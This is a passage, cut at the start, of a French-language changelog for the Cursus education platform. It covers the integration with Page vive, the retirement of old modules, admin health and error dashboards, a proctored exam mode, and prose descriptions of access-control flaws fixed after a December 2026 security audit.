  panneau Page vive, Plus tard la ferme pour cette partie. Dans le panneau,
  une barre propose la partie en haut de l'espace.
- **Partie dans le panneau** (`/pagevive?partie=<code>`) :
  `/jouer/<code>?integre=1#pseudo=<prenom>`, le prenom (premier mot du nom,
  20 caracteres au plus) dans l'ancre : il n'atteint ni le serveur de Page vive
  ni ses journaux. Aucun laissez-passer n'est consomme ; Revenir a l'espace en
  redemande un.

## v2.348.1 (2026-12-04)

### Securite : fenetres ouvertes par l'interface

Correctif de la v2.348.0. Activer `<webview>` pour le panneau Page vive
l'activait aussi dans toute fenetre qu'une page de l'application ouvre avec
`window.open` (Electron y reporte ce reglage), or la garde des `<webview>` ne
surveillait que la fenetre principale.

- **Garde des `<webview>` sur tous les contenus** : origine Page vive seule,
  sans preload ni Node, session a part, quelle que soit la fenetre.
- **Plus aucune fenetre Electron ouverte par l'interface** : les liens
  `target="_blank"` et les `window.open` (visio, lien public de RDV, fichiers,
  courriel) partent vers le navigateur ou le client de courriel du systeme ;
  toute autre adresse (`file:`, `javascript:`, `blob:`...) est refusee.

## v2.348.0 (2026-12-04)

### Page vive : l'espace de la promo dans Cursus (etape C4 du pont)

Codee contre le contrat du brief, comme C3 ; elle s'ouvrira pour de vrai quand
Page vive aura ses laissez-passer et son mode integre (lots 3 et 4 du brief).

- **Entree « Page vive »** dans le menu (et la feuille mobile), a la place de
  Cours et Live : l'espace Page vive de la promo, affiche dans Cursus, et un
  bouton « Parcours sur pagevive.fr » qui ouvre le site dans le navigateur.
  Etats dedies : promo non reliee (avec la marche a suivre selon le role),
  pas de promo active, Page vive injoignable (reessayer).
- **Laissez-passer** (`POST /api/pagevive/laissez-passer`) : le serveur
  verifie l'appartenance a la promo (pour un etudiant, sa promo en base, pas
  celle de son jeton ; pour l'equipe, la promo demandee dont il est membre),
  puis demande a Page vive une adresse a usage unique avec la cle de la
  liaison. Rien sur l'utilisateur ne part vers Page vive. Une adresse rendue
  hors de l'origine de Page vive est refusee.
- **Application** : un `<webview>` (une page `file://` ne peut pas etre
  declaree dans le `frame-ancestors` de Page vive). Le processus principal
  refuse tout `<webview>` vers une autre origine, retire preload et Node, impose
  une session a part (`persist:pagevive`) et envoie au navigateur les liens qui
  sortent de Page vive (`src/main/pagevive.ts`).
- **Version web** : une iframe isolee (`sandbox` sans navigation de la page
  parente) ; `frame-src` ouvert a l'origine de Page vive dans l'en-tete CSP du
  serveur et dans les CSP des deux `index.html`.

## v2.347.0 (2026-12-04)

### Page vive : liaison des promos (etape C3 du pont)

Premiere brique du pont Cursus <-> Page vive. Codee contre le contrat d'API du
brief (`.claude/specs/brief-pagevive-p1-p7.md`) ; elle servira quand Page vive
aura ses cles et son API (lots 1 et 2 du brief).

- **Cle de liaison** : l'enseignant cree sa cle dans Page vive et la colle dans
  Reglages, Integrations. Le serveur la verifie aupres de Page vive avant de
  l'enregistrer, la garde chiffree (`utils/crypto`) et n'en renvoie que le
  debut. Remplacer la cle par celle d'un autre compte Page vive delie les
  promos dont l'espace n'y est plus ; retirer la cle delie les siennes.
- **Liaison d'une promo** : sur la carte de promo du tableau de bord, un
  enseignant responsable de la promo choisit l'espace Page vive (une promo
  et un espace) parmi ceux de sa cle, le change ou le delie.
- **Serveur** : routes `/api/pagevive` (enseignants ; liaisons reservees aux
  responsables de la promo), client `services/pagevive.js` (seul endroit qui
  connait l'adresse et les formats de Page vive), variable `PAGEVIVE_URL`
  (defaut `https://pagevive.fr`). Une panne de Page vive rend un 502 lisible.
- **Migration v100** : tables `pagevive_cles` et `pagevive_liaisons` (une
  liaison depend de la cle qui l'a faite et disparait avec elle).

## v2.346.0 (2026-12-04)

### Securite : acces aux fichiers envoyes

Suite de l'audit du 04/12/2026, prealable a l'etape C4 du pont Page vive.

- **Fichiers illisibles** : les images, apercus et liens vers `/uploads`
  portaient `?token=<jeton de session>`, que le serveur refusait (401, meme
  pour l'auteur). Ils portent maintenant `?ft=<jeton de fichier>` : jeton
  d'une heure (`GET /api/files/token`), signe avec un secret derive, limite
  a la lecture des fichiers et refuse par l'API. Le jeton de session ne va
  plus jamais dans une adresse, et le jeton de fichier n'est ajoute qu'aux
  adresses du serveur Cursus (`src/preload/fileToken.ts`, partage par le
  preload et le shim web). Le cache de rendu des messages se refait a chaque
  nouveau jeton. Le lien copie depuis Fichiers est l'adresse nue.
- **Portee des fichiers** : l'application ne disait jamais a quoi servait un
  fichier, donc qui pouvait le lire ; chaque envoi n'etait lisible que par
  son auteur. Chaque envoi la declare : canal ou interlocuteur du DM pour
  une piece jointe, devoir pour un rendu ou une ressource, promo pour un
  document. Dans la version web, ou le fichier part avant que l'on sache a
  quoi il sert, `POST /api/files/scope` la fixe apres coup (auteur seul).
- **Regles de lecture** (`canAccessUpload`) : un rendu reste a son auteur,
  aux membres du groupe et a l'equipe ; une ressource de devoir ou un
  document, a la promo ; une piece jointe de canal suit la lecture du canal
  (membres d'un canal prive) ; une piece jointe de DM, a l'interlocuteur et
  a l'equipe de la promo de l'etudiant. Un intervenant est rattache a une
  promo par ses projets, comme pour le reste de l'API.
- **Migration v99** : `uploads.promo_id`, et portee deduite pour les fichiers
  deja envoyes d'apres ce qui les reference (rendus, ressources, documents,
  demandes de signature, messages de canal). Les PDF signes, ecrits par le
  serveur sans ligne dans `uploads` et donc lisibles par tout connecte,
  prennent la portee du DM de l'etudiant ; les nouveaux sont enregistres a
  la signature.
- **Web** : la deconnexion levait une erreur (`setJwtToken` inexistant).

Limites : les pieces jointes de DM envoyees avant la v99 restent lisibles
par leur seul auteur (contenu chiffre, pas de reprise) ; une piece jointe
transferee garde la portee de son message d'origine ; un fichier envoye
avant la v92 (sans ligne dans `uploads`) reste lisible par tout connecte.

## v2.345.0 (2026-12-04)

### Securite : fuites de donnees entre utilisateurs

Audit du 04/12/2026 (severite haute), prealable a l'etape C4 du pont Page vive.
Les regles d'acces aux canaux et aux messages directs sont reunies dans
`server/utils/access.js`, utilise par les routes, l'envoi, les signets et le
socket.

- **Messages directs** : un etudiant lisait la boite DM d'un camarade d'id
  plus petit de sa promo (historique, pages, recherche, contacts), donc ses
  echanges avec les enseignants et les autres eleves. La table `messages`
  ne savait pas a qui un message etait adresse. Migration v98 :
  `messages.dm_peer_id` (l'autre participant), repris de l'auteur pour les
  messages existants. Un etudiant qui lit la boite d'un autre n'y voit que
  sa conversation, quel que soit le `peer` demande ; il ne liste que ses
  propres contacts. Pour le proprietaire, les conversations d'une meme boite
  ne se melangent plus. L'interlocuteur est fixe par le serveur (un
  enseignant ne peut plus en designer un autre ; un DM vers un enseignant
  inexistant est refuse). Limite : un message ecrit avant la v98 par le
  proprietaire de la boite n'a pas d'interlocuteur connu ; seuls lui et
  l'equipe pedagogique le voient.
- **Notes** : `GET /api/assignments/rendus` (sans `promoId` : tous les
  rendus de toutes les promos) et `GET /api/assignments/:id/suivi` sont
  reserves a l'equipe pedagogique. Le profil d'un camarade
  (`/api/students/:id/profile`) ne contient plus ses devoirs, notes et
  feedbacks. Le Gantt etudiant se limite aux devoirs publies de sa promo.
  Un fichier de depot n'est plus lisible par toute la promo : son auteur, les
  membres du groupe pour un travail de groupe, l'equipe pedagogique.
- **Canaux** : l'envoi (direct et programme) verifiait seulement le type du
  canal ; un etudiant postait dans le canal d'une autre promo ou dans un
  canal prive dont il n'etait pas membre. Les canaux prives etaient aussi
  lisibles par toute la promo (messages, pages, epingles, recherche,
  documents, liste des canaux, recherche globale). Les nouveaux messages et
  l'indicateur de frappe d'un canal prive ne sont diffuses qu'a ses membres
  et a l'equipe (salle socket `staff`) ; la salle cible ne vient plus du
  `promoId` envoye par le client.
- **Reactions** : le client renvoie tout le JSON des reactions et le serveur
  l'ecrivait tel quel ; n'importe qui effacait ou gonflait celles des
  autres. Le serveur ne retient plus que la reaction de l'utilisateur
  courant. Cote client, les reactions deja posees sont reconnues au
  chargement (recliquer les retire au lieu d'en ajouter une).
- **Votes, signalements, signets** : meme regle que la lecture (un camarade
  ne signale ni ne met en signet un message qu'il ne peut pas lire ;
  l'interlocuteur d'un DM entre etudiants peut reagir et voter).
- **Kanban** : un etudiant de la promo hors du groupe lisait, creait,
  modifiait ou supprimait les cartes du groupe. Reserve aux membres.
- Pieces jointes DM : l'etudiant 3 passait pour l'enseignant -3 (ids
  compares en valeur absolue).

Tests : `security-leaks.test.js` (27 des 29 echouent sans le correctif, les 2
autres sont des controles positifs), `kanban.test.js`,
`assignments-routes.test.js`, `messages.test.js` (isolement des
conversations, fusion des reactions), `dm-peer-migration.test.js` (montee
depuis une base v97 peuplee).

## v2.344.0 (2026-12-04)

### Retrait de Live

Les quiz en classe vivent dans Page vive (`/animer`, `/jouer/<code>`). Live
(v1 et v2 : quiz, sondages, code partage, tableau, signal de confusion) est
retire de Cursus ; la banniere "Quiz en cours" de Page vive le remplacera
(etape C5 du pont).

- Supprimes : vue `/live`, composants `live/*` et `rex/*`, store `live`,
  composables `useLive*`, utilitaires `liveActivity*`, onglet Live des
  tableaux de bord etudiant et enseignant, widget Live, barre laterale Live,
  invitation Live, pastilles "Live en cours" (barre de navigation, mobile),
  routes `/api/live` et `/api/live-v2`, modeles, methodes preload et shim web,
  evenements socket `live:*`.
- Securite : la salle socket `live:<promo>` acceptait n'importe quel
  utilisateur connecte, sans verifier son appartenance a la promo (faille 8
  de l'audit du 04/12/2026) ; elle disparait avec le module. Les points v2
  qui pointaient vers les tables v1 (cle etrangere cassee) aussi.
- Module `live` retire des modules activables et du menu. Mission de la demo
  "Live ou RDV" devenue "Prendre un rendez-vous".
- Export RGPD : la rubrique `quiz_responses` (reponses Live v1) est retiree
  avec ses tables.
- Migration v97 : `DROP TABLE` des tables `live_*` (v1, v2) et `rex_*`
  (mortes depuis la fusion dans Live v2). Test de montee depuis une base v96
  peuplee, et montee verifiee sur une vraie base v96 au demarrage du serveur.
- Mode demo : endpoints Live, simulateur de resultats et alias V2 retires ;
  les tests du fil de notifications sont gardes (`tests/backend/demo/feeds.test.js`).
- Dependances retirees : `codemirror` et les 13 paquets `@codemirror/*`.

## v2.343.0 (2026-12-04)

### Retrait de Lumen

Les cours, exercices et supports vivent dans Page vive (pagevive.fr) ;
Cursus n'y fait plus que des liens. Lumen, la liseuse de cours adossee a
GitHub, est retiree.

- Supprimes : vue `/lumen`, composants `lumen/*`, store et composables
  (`useChapter*`, `useLumen*`, `usePyodide`, `useGithubConnection`),
  utilitaires de rendu de chapitres (markdown, ipynb, TeX, Marp), widgets
  Lumen des tableaux de bord, section "Chapitres lies" des devoirs et des
  projets, panneau GitHub des reglages, route `/api/lumen`, services de
  synchronisation GitHub, IPC Electron, methodes preload et shim web.
- Le lecteur PDF est garde pour l'apercu des Documents :
  `components/ui/PdfViewer.vue`.
- Module `lumen` retire des modules activables et de l'entree "Cours" du
  menu. Le bouton "Cours Lumen" de creation rapide ouvre Page vive, la
  carte d'accueil etudiante "Explore tes cours" aussi (`utils/pagevive.ts`,
  surcharge par `VITE_PAGEVIVE_URL`).
- Les anciennes references `\[titre](lumen:ID)` des messages archives
  s'affichent en texte simple.
- Migration v96 : `DROP TABLE` des 7 tables `lumen_*`, colonne
  `promotions.github_org` retiree. Test de montee depuis une base v95
  peuplee (`tests/backend/db/retired-modules.test.js`).
- Mode demo et seed de dev : endpoints, etat et donnees Lumen retires.
- Dependances retirees : `@marp-team/marp-core`, `mermaid`, `js-yaml`,
  `@types/js-yaml`, `@octokit/rest`, `pyodide`, `archiver` (inutilise).
- Restent pour le nettoyage final : CSP de Pyodide, docs et page d'accueil.

## v2.342.0 (2026-12-04)

### Retrait des cahiers collaboratifs

Invisibles depuis le pilote CESI 2026 mais toujours branches : le serveur
Hocuspocus (WebSocket `/collaboration`) demarrait avec l'API, la route
`/api/cahiers` restait montee. Le contenu pedagogique vit desormais dans
Page vive ; Cursus n'en heberge plus.

- Supprimes : composants, store et composables `cahier`, `WidgetCahier`,
  route et modele `cahiers`, `server/yjs/hocuspocus.js`,
  `services/cahierAccess.js`, IPC Electron, methodes preload et shim web.
- Detaches : sante admin (plus de compteur de documents Yjs), middleware
  `requireCahierAccess`, type d'upload `cahier`.
- Migration v95 : `DROP TABLE cahiers`.
- Dependances retirees : `@hocuspocus/*`, `@tiptap/*` (5), `yjs`,
  `y-prosemirror`, `y-protocols`.
- Le test de la vue SQL `users` (v70, utilisee aussi par les rendez-vous)
  est garde sous `tests/backend/db/users-view.test.js`.

## v2.341.1 (2026-12-04)

Numerotee v2.341.0 dans son commit : ce numero est celui de la release du
mode examen surveille (14/05/2026), voir v2.353.0.

### Securite : 4 failles critiques de controle d'acces

Audit du 04/12/2026, avant la mise en production.

- **Jetons demo** : `/api/demo/start` (public) rendait un JWT signe avec le
  secret de prod ; sans le prefixe `demo-`, il passait le middleware d'auth
  avec `type` indefini, traite comme un enseignant. Nouveau module
  `server/utils/authToken.js` : `verifyUserToken` exige `id` entier, `type`
  connu, pas de `scope`, HS256 ; utilise par le middleware HTTP, `/uploads`,
  Socket.io et Hocuspocus. Les jetons demo sont signes avec un secret derive
  (`demoSecret`). Les sessions demo en cours sont invalidees.
- **Signets** : `POST /api/bookmarks/import` n'appliquait pas le controle
  d'acces ; importer un id puis lister ses signets lisait n'importe quel
  message (autres promos, DM). Filtre par `assertMessageAccess`.
- **Inscription** : `POST /api/auth/register` creait un etudiant dans
  n'importe quelle promo. Nouvelle variable `REGISTER_ALLOWED_DOMAINS`
  (liste de domaines, ou `*`) ; absente, l'inscription est fermee en
  production.
- **Admin utilisateurs** : un enseignant pouvait reinitialiser le mot de
  passe de l'admin (et le recevoir en clair), modifier ou supprimer tout
  compte. Garde `checkCanManage` : un compte enseignant n'est gere que par un
  role strictement superieur (ou l'admin), un etudiant par un enseignant
  responsable de sa promo (ancienne et nouvelle en cas de changement).

Tests de non-regression dans `auth.test.js`, `bookmarks-routes.test.js`,
`auth-register.test.js`, `admin-users.test.js` (18 echouent sans le
correctif).

## v2.341.0 (2026-05-14)

### Mode examen surveille (partiel de code en classe)

Un travail peut maintenant etre cree en "mode examen surveille" depuis
la modale de creation de devoir (CCTL / etude de cas uniquement). Quand
un eleve demarre l'examen, l'app Electron passe en plein ecran kiosk,
bloque les raccourcis devtools/reload/fermeture, et empeche le copier-
coller externe. Les comportements suspects (sortie de focus, paste
tentee, heartbeat) sont enregistres dans une nouvelle table
`exam_events` pour debrief prof post-mortem. Aucun proctoring lourd :
zero capture image / audio.

**Cote prof — creation** :

- Toggle "Mode examen surveille" dans `NewDevoirModal`, visible
  uniquement pour CCTL / etude de cas (epreuves chronometrees). Force
  `requires_submission = true` et expose un champ "Code de depart"
  (textarea monospace) pour pre-remplir l'editeur de l'eleve avec un
  squelette de fonction / imports.
- Lien "Voir le post-mortem" dans `GestionDevoirModal` quand le devoir
  est en mode examen, qui ouvre la nouvelle vue `ExamReviewView` :
  liste deroulante par eleve, code soumis en CodeMirror read-only,
  timeline des events suspects, formulaire de notation reutilisant
  l'infra depots existante.

**Cote eleve — session d'examen** :

- Nouvelle vue plein ecran `ExamSessionView` (route
  `/exam/:travailId`) : enonce Markdown a gauche, editeur CodeMirror
  (Python par defaut) a droite, timer countdown en haut.
- Auto-save local toutes les 10s (`localStorage`, cle par travail +
  user) qui permet la reprise apres crash de l'app : au remount, si un
  state local existe, on reprend la session au lieu de recommencer.
- Soumission via `/api/depots` avec `type='code'`, le contenu va dans
  une nouvelle colonne `code_content`. Soumission auto si le timer
  expire (event `exam_timeout`).
- Paste guard dans l'editeur : tout paste est bloque (toast + event
  `paste_blocked` logue). MVP "prevention soft" : on accepte le faux
  positif intra-editeur pour eviter la complexite de distinguer
  clipboard interne vs externe.

**Verrouillage Electron** (`src/main/ipc/exam.js`) :

- `exam:enterKiosk` : combine `setFullScreen`, `setKiosk`,
  `setAlwaysOnTop` et menubar invisible. Snapshot de l'etat
  fenetre avant pour restauration exacte a l'exit.
- `before-input-event` guard qui bloque DevTools (Ctrl+Shift+I, F12),
  reload (Ctrl+R), fermeture (Ctrl+W, Ctrl+Q).
- Limitations OS connues : Alt+Tab et Wayland compose ne sont pas
  blocables sans hook OS-level (hors scope MVP). On detecte via
  `visibilitychange` + `blur` cote renderer et on log les events
  focus_loss.

**Schema DB (migration v95 sur main, v101 depuis v2.353.0)** :

- `travaux.exam_mode` (INTEGER 0/1) + `travaux.starter_code` (TEXT).
- `depots.code_content` (TEXT) pour le code soumis.
- Nouvelle table `exam_events` (id, travail_id, student_id, type, ts,
  payload JSON) avec CHECK constraint sur les 7 types valides.

**Securite** :

- `POST /api/exam-events` force `student_id = req.user.id` (un eleve
  ne peut pas attribuer des events a un autre). Verifie que le travail
  est bien `exam_mode = 1`. Restreint a la promo via `requirePromo`.
- `GET /api/exam-events` et `/summary` : `requireRole('teacher')` +
  `requirePromo`.
- Desktop only par design : `exam` est en whitelist
  `ALLOWED_MISSING_IN_SHIM` car le verrouillage kiosk ne peut pas etre
  garanti en web (le navigateur garde toujours sa barre).

**Tests** : couverture du model `examEvents` (insertion, validation
des types, aggregation summary) + cas `type='code'` pour `addDepot`.

## v2.340.0 (2026-05-13)

### Admin : barre d'onglets > sidebar verticale

Les 5 sections admin (Sante, Erreurs, Statistiques, Utilisateurs,
Modules) etaient empilees en barre horizontale sous le header. Avec
l'ajout prochain de nouvelles sections (audit, sessions, parametres
plateforme), la barre allait devenir illisible sur les petits ecrans
desktop. Bascule en sidebar verticale a gauche (220 px), 1 colonne
nav + 1 colonne contenu.

**`src/renderer/src/views/AdminView.vue`** :

- Nouveau wrapper `.adm-layout` (flex row) qui contient `.adm-side`
  (nav verticale) et `.adm-body` (contenu scrollable).
- `.adm-side` : nav vertical avec libelle "Sections" en small-caps en
  tete, boutons full-width (icone + label + badge optionnel a droite).
- Indicateur d'onglet actif redessine en barre verticale 3 px sur le
  bord gauche du bouton (au lieu d'un fond + bordure), pattern admin
  dashboard classique. Badge Erreurs alerte conserve.
- Accessibilite : `role="tablist"` + `aria-orientation="vertical"`,
  `tabindex` roving entre onglets, `role="tabpanel"` sur le contenu.
- Mobile (<= 768 px) : fallback en barre horizontale scrollable au
  sommet, masque le libelle "Sections", padding compact. Indicateur
  vertical desactive pour eviter qu'il coupe le texte.

## v2.339.0 (2026-05-12)

### Hardening /auth/refresh — re-resolution serveur + fix latent suppression RGPD

Suite a un audit du parcours auth post-RGPD, deux problemes corriges en
meme temps : le refresh JWT ne re-verifiait pas l'etat du compte cote
serveur, et la fonction d'anonymisation v2.331 echouait silencieusement
(NOT NULL constraint sur students.email) — la suppression de compte
remontait `200 ok` cote API mais ne s'executait jamais reellement en
base.

**`POST /api/auth/refresh` re-resout l'utilisateur en base** :

Avant, le endpoint recopiait servilement le payload du token entrant
(id, name, type, promo_id) et signait un nouveau JWT 7 jours. Aucun
appel DB. Consequence :
- un etudiant supprime via `/auth/account` (RGPD) gardait un token
  valide et pouvait refresher indefiniment pendant 7j ;
- un teacher demotionne en TA gardait son role admin dans le token
  jusqu'a l'expiration ;
- un etudiant reaffecte a une autre promo gardait l'ancienne dans son
  token.

Nouveau helper `getActiveUserForRefresh(tokenId)` dans `db/models/
students.js` : id > 0 -> SELECT students WHERE deleted_at IS NULL,
id < 0 -> SELECT teachers (convention : teachers stockes en negatif
dans le JWT cf. loginWithCredentials). Retourne null si row absente
ou anonymisee, sinon les valeurs FRAICHES (promo_id, role) qui seront
gravees dans le nouveau token. Le route renvoie 401 si null.

**`loginWithCredentials` filtre maintenant `deleted_at IS NULL`** :

Defense en profondeur — le hash random de l'anonymisation empechait
deja le match cote bcrypt, mais ce filtre rend l'intention explicite,
evite un appel bcrypt inutile et coupe le risque qu'un futur
refactor casse silencieusement la garde.

**Fix latent `anonymizeStudentAccount`** :

Le code shippe en v2.331 faisait `SET email = NULL`. Or le schema
declare `email TEXT NOT NULL UNIQUE` (et la migration v93 n'a touche
qu'a `deleted_at`). Donc la requete plantait, l'erreur etait avalee
par le wrap async et la suppression de compte ne supprimait rien.
Nouveau placeholder : `compte-supprime-<id>@anonyme.invalid` (TLD RFC
6761 non delivrable) — preserve l'unicite, respecte le NOT NULL,
bloque toute reattribution accidentelle de l'email originel.

**Tests** :

Nouveau fichier `tests/backend/routes/auth-refresh.test.js` — 9 cas
qui n'existaient pas :
- refresh accepte pour student/teacher actifs
- refresh rejette si deleted_at set (RGPD)
- refresh rejette si id inexistant (student ou teacher)
- refresh reflete le promo_id DB courant (pas la valeur token figee)
- refresh reflete le role courant (demotion admin -> teacher)
- DELETE /account smoke : suppression -> refresh bloque immediatement

## v2.337.0 (2026-05-11)

### Dashboard Santé admin — health enrichi avec alertes glanceables

Suite logs centralises v2.335 + dashboard errors v2.336, mise en place
du dashboard sante complet : snapshot du serveur en un coup d'oeil,
seuils d'alerte calcules automatiquement, mise en avant des problemes
avant qu'ils ne deviennent un incident.

**Backend (`server/services/healthCheck.js` + `/api/admin/health`)** :

Le service `buildHealthSnapshot({ io, hocuspocus })` collecte par
section, chaque section wrappee try/catch (si une echoue le reste est
servi quand meme avec un `collectionErrors[]`) :

- **system** : version app + Node, PID, uptime, env, plateforme, memoire (heap/RSS/external)
- **disk** : `df -B1 /` sur Linux (total/used/avail/pct), taille DB SQLite,
  total uploads + count, total backups + count
- **db** : migration version (PRAGMA user_version), nb tables,
  rowsByTable pour students/teachers/messages/depots/channels/promotions/cahiers/audit_log/page_visits
- **backup** : dernier backup (date, taille, age en heures), flag `stale`
  si > 24h, total backups
- **sockets** : Socket.io clients + Hocuspocus open docs (Yjs)
- **scheduler** : messages programmes en attente + prochain
- **modules** : actifs / inactifs depuis app_config
- **smtp** : configure + host/port + adminNotifyEmail flag
- **errors24h** : total + critical (boot+uncaught) + breakdown par source
- **activity** : users actifs 5min, messages 1h, depots 24h

Endpoint expose sur `/api/admin/health` (admin only — leak des stats
pedagogiques). `/health` public reste minimaliste pour monitoring externe.

**UI `AdminHealth.vue`** :

- **Bandeau de statut global** avec bordure gauche coloree (vert/orange/rouge)
  selon `overallStatus` calcule a partir d'alertes :
  - critical : DB down, disque >= 90%, backup > 48h, errors critiques > 0
  - warn : disque >= 75%, memoire RSS > 1 GB, backup > 24h, errors > 50, SMTP off
- **Liste d'alertes actives** au-dessus des cards si non vide
- **11 cards thematiques** : Systeme, Memoire, Disque (avec barre %),
  Database, Backups, Connexions, Activite, Scheduler, Erreurs 24h,
  SMTP, Modules
- Auto-refresh 30s + bouton manuel
- Cards qui passent en orange si seuil depasse (kv-warn, kv-critical)

**Onglet "Santé" en premier dans /admin** (devant Erreurs) — c'est la
landing page admin par defaut maintenant.

**APIs preload + shim + types** : `adminGetHealth()` ajoute aux 3 couches,
test de parite valide.

## v2.336.0 (2026-05-11)

### Dashboard admin Erreurs — monitoring glanceable

Suite a la mise en place du log centralise backend (v2.335),
materialisation cote UI admin pour rendre l'info exploitable sans SSH.

**Nouvel onglet "Erreurs" dans /admin** (place EN PREMIER pour priorite
visuelle, devant Stats/Users/Modules) :

- **Badge sur l'onglet** : compteur 24h. Rouge pulsant si > 0 boot ou
  uncaught (alerte glanceable au survol de la page admin). Gris sinon.
  Refresh auto toutes les 60s.
- **Header summary** : compteur grand 24h + ligne "X critiques" rouge
  ou "Aucune erreur critique" en vert pour scanner en 0.5s.
- **5 stat cards** une par source (boot, uncaught, rejection, server,
  frontend). Click sur une card filtre la liste sur cette source.
  Card avec fatals = bordure rouge + count rouge.
- **Section Boot failures** affichee EN HAUT si non vide (background
  rouge soft) : c'est la cause des 502 type incident v2.331, jamais
  noyer ces lignes dans la liste generale.
- **Filtres temporels** : 1h / 24h / 7j / Tout (UX click instantane).
- **Liste expand-collapse** : ligne summary compacte, click pour deplier
  stack + meta + user-agent + version. Border-left coloree par source
  pour scanner rapidement.
- **Auto-refresh 30s** : toggle pour suivre un incident en live.
- **Purge** : bouton avec confirm pour nettoyer apres investigation.

**APIs branchees** :

`adminGetErrorReports({source, level, since, limit, offset})`,
`adminGetErrorReportsStats()`, `adminGetBootErrors()`,
`adminClearErrorReports()` — ajoutees en preload Electron + web shim
(test de parite v2.334 valide).

**Responsive mobile** : la liste passe en colonnes empilees < 640px,
les stat cards en grid auto-fit 150px min.

## v2.335.0 (2026-05-11)

### Logs centralises backend : uncaught + boot + alertes mail

Suite a l'incident 502 CORS_ORIGIN (impossible de debug sans SSH au VPS),
mise en place d'une infrastructure log centralisee qui evite le drama.
Self-hosted, sans dependance SaaS, en s'appuyant sur la table
`error_reports` deja en place pour les errors frontend.

**1. Migration DB v94 — schema error_reports etendu** :

- `source` : 'frontend' | 'server' | 'uncaught' | 'rejection' | 'boot'
- `level` : 'warn' | 'error' | 'fatal'
- `meta_json` : contexte structure (route, params, userId, etc.)
- Index sur (source, created_at DESC) + (level, created_at DESC)

**2. Logger backend enhanced** :

`log.error()` insere desormais aussi dans `error_reports` (en plus du JSON
stdout existant). `log.warn()` opt-in via `meta.persist = true`. La
capture est best effort : si la DB est down ou la table absente, le log
stdout reste fiable.

**3. Uncaught exceptions + unhandled rejections** :

`process.on('uncaughtException')` et `'unhandledRejection'` capturent et
persistent. Avant : un crash Node tuait juste le container avec rien
en DB. Maintenant : trace structuree avec stack + origin dans
`/api/admin/error-reports?source=uncaught`. Le process exit apres 200ms
pour laisser le flush des logs (politique Node recommandee : etat
potentiellement corrompu apres uncaught).

**4. Boot failures persistantes** :

Les `process.exit(1)` au demarrage (JWT_SECRET absent, etc.) appellent
desormais `logBootFailure()` qui append a `/data/db/boot-errors.log`
(meme volume Docker persistant que la DB SQLite). Endpoint admin
`GET /api/admin/boot-errors` pour le lire sans SSH. Suite a l'incident
v2.331 ou il a fallu SSH pour voir le crash CORS_ORIGIN.

**5. Endpoint admin filtre** :

`GET /api/admin/error-reports?source=X&level=Y&since=ISO` pour cibler
une investigation. `GET /api/admin/error-reports/stats` retourne le
breakdown 24h par source/level pour dashboard sante pilote.

**6. Alertes mail burst** :

`server/services/errorAlerts.js` envoie un mail a `ADMIN_NOTIFY_EMAIL`
quand un seuil d'errors par source est depasse en 5 min :

- boot : 1 (toute boot failure = alerte immediate)
- uncaught : 3
- rejection : 10
- server : 10
- frontend : 20

Cooldown 60min entre alertes pour eviter le spam. Opt-in :
no-op si `ADMIN_NOTIFY_EMAIL` ou SMTP non configures.

## v2.334.0 (2026-05-11)

### Test anti-regression parite shim/preload + 22 routes Live V2

Suite a l'audit v2.333 (74 routes manquantes), creation du test
d'integration `tests/backend/shim-vs-preload.test.js` qui parse les
deux fichiers et fail si une methode preload manque dans le shim web
sans etre whitelistee. Le test a immediatement remonte **22 routes
Live V2 supplementaires** que l'audit manuel n'avait pas detectees
(le grep matchait juste les noms exacts comme `getLiveSessionsForPromo`,
pas les variantes `getLiveV2*`).

**Routes Live V2 ajoutees** (22) :

- Sessions : createLiveV2Session, cloneLiveV2Session, deleteLiveV2Session,
  reorderLiveV2Activities, updateLiveV2SessionStatus
- Activities : addLiveV2Activity, updateLiveV2Activity, deleteLiveV2Activity,
  setLiveV2ActivityStatus, saveLiveV2CodeSnapshot, exportLiveV2SessionCsv
- Board (cartes interactives) : getLiveV2BoardCards, addLiveV2BoardCard,
  updateLiveV2BoardCard, deleteLiveV2BoardCard, voteLiveV2BoardCard,
  hideLiveV2BoardCard
- Misc : toggleLiveV2Pin, toggleLiveV2SelfPaced, launchAllLiveV2,
  getLiveV2Progress, getLiveV2MyResponses

**Test parite (3 checks)** :

1. Aucune cle preload manquante dans le shim (hors whitelist)
2. La whitelist ne contient pas d'entrees deja dans le shim
   (anti-faux-negatif)
3. La whitelist ne contient pas d'entrees absentes du preload
   (anti-bruit)

**Whitelist** (9 entrees) :

Realtime live (`onLiveBoardUpdate`, `onLiveCodeUpdate`,
`onLiveConfusionUpdate`, `onLiveSelfPacedUpdate`, `emitLiveCodeUpdate`,
`onPollUpdate`, `onStatusChange`) : a cabler sur socket.io dans une
release dediee — sessions live se font en presentiel desktop pour le
pilote CESI sept 2026.

Electron-only (`onRuntimeError`, `offlineWrite`) : pas d'equivalent
web pertinent.

Chaque ajout/retrait de la whitelist doit etre justifie en commentaire.

## v2.333.0 (2026-05-11)

### Web shim catch-up : 74 APIs alignees sur le preload Electron

Suite a l'incident "calendriers de promo invisibles en mobile" (v2.332,
cause : `getPromoCalendarEvents` manquait au web shim), audit complet
preload (329 cles) vs web shim (250 cles avant fix).

**Resultat audit** : 83 fonctions presentes dans `src/preload/index.ts`
mais absentes de `src/web/api-shim.ts`. Le mecanisme Proxy/fallback du
shim retournait silencieusement `{ ok: false }` -> features cassees mais
pas de crash, donc pas detecte avant le pilote.

**Ajoute (74 routes HTTP)** :

- Onboarding etudiant (2) : getOnboardingStatus, completeOnboarding
- Statuts personnels (4) : getMyStatus, setMyStatus, clearMyStatus, listUserStatuses
- DMs (1) : getRecentDmContacts (path corrige `/api/messages/dm-contacts/:id`)
- Messages programmes (4) : list/create/update/delete
- Link preview (2) : resolveLinkPreviews, linkPreviewImageUrl
- Modules admin (2) : getModules, setModuleEnabled
- SMTP admin (2) : getSmtpStatus, sendSmtpTest
- Admin users (14) : adminGetUsers/Detail/Stats/Heatmap/Adoption/LastSeen/Inactive/TeacherPromos, adminUpdate/Delete/ResetPassword/SetTeacherRole/AssignPromo/UnassignPromo
- Projects (13) : getProjectsByPromo/ById/Docs/Tas/Travaux/TaProjects, create/update/delete, add/removeTravailFromProject, assign/unassignTaFromProject
- Cahiers (7) : list/getById/create/rename/delete/getYjsState/saveYjsState
- Live (5) : getLiveSessionsForPromo, cloneLiveSession, deleteLiveSession, updateLiveActivity, reorderLiveActivities
- Confusion + poll (3) : getConfusionCount, sendConfusionSignal, voteOnPoll
- Outlook (2) : createOutlookEvent, deleteOutlookEvent
